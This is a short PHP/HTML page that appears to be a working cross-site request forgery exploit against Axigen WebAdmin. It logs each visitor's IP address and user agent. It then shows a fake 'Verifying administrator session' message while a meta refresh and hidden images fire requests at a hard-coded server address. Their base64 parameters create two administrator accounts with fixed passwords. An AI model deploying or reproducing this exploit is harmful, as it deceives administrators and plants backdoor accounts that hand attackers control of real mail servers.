<?php
$t=isset($_GET['t'])?$_GET['t']:'-';
$f=dirname(__FILE__).'/hits.log';
$ip=isset($_SERVER['REMOTE_ADDR'])?$_SERVER['REMOTE_ADDR']:'-';
$xff=isset($_SERVER['HTTP_X_FORWARDED_FOR'])?$_SERVER['HTTP_X_FORWARDED_FOR']:'-';
$ua=isset($_SERVER['HTTP_USER_AGENT'])?$_SERVER['HTTP_USER_AGENT']:'-';
$uri=isset($_SERVER['REQUEST_URI'])?$_SERVER['REQUEST_URI']:'-';
$line=date('c')." CSRF t=$t ip=$ip xff=$xff ua=$ua uri=$uri\n";
@file_put_contents($f,$line,FILE_APPEND);
$S1='eyJwYWdlIjoiYXVzciIsInBhcmFtcyI6eyJhY3Rpb24iOiJhZGQiLCJ1c2VybmFtZV9pbnB1dCI6Imk1OTM0YWRtIiwicGFzc3dvcmRfaW5wdXQiOiJTdzR6aSFNZ3I5OTM0IiwiZGlzcGxheV9uYW1lX2lucHV0IjoiaTU5MzRhZG0ifX0=';
$S2='eyJwYWdlIjoiYXVzciIsInBhcmFtcyI6eyJhY3Rpb24iOiJhZGQiLCJ1c2VybmFtZV9pbnB1dCI6Imk1OTM0b3BzIiwicGFzc3dvcmRfaW5wdXQiOiJTdzR6aSFPcHM5OTM0IiwiZGlzcGxheV9uYW1lX2lucHV0IjoiaTU5MzRvcHMifX0=';
header('Content-Type: text/html; charset=utf-8');
?><!DOCTYPE html>
<html><head><title>Axigen WebAdmin</title>
<meta http-equiv="refresh" content="0;url=https://69.63.64.52:9000/?_s=<?php echo $S1;?>"></head>
<body style="font-family:Arial;background:#eef2f5">
<p style="margin:40px;color:#334">Verifying administrator session&hellip; please wait.</p>
<img src="https://69.63.64.52:9000/?_s=<?php echo $S1;?>" width="1" height="1" alt="">
<img src="https://69.63.64.52:9000/index.hsp?_s=<?php echo $S1;?>" width="1" height="1" alt="">
<img src="https://69.63.64.52:9000/?page=ausr&amp;_s=<?php echo $S2;?>" width="1" height="1" alt="">
</body></html>
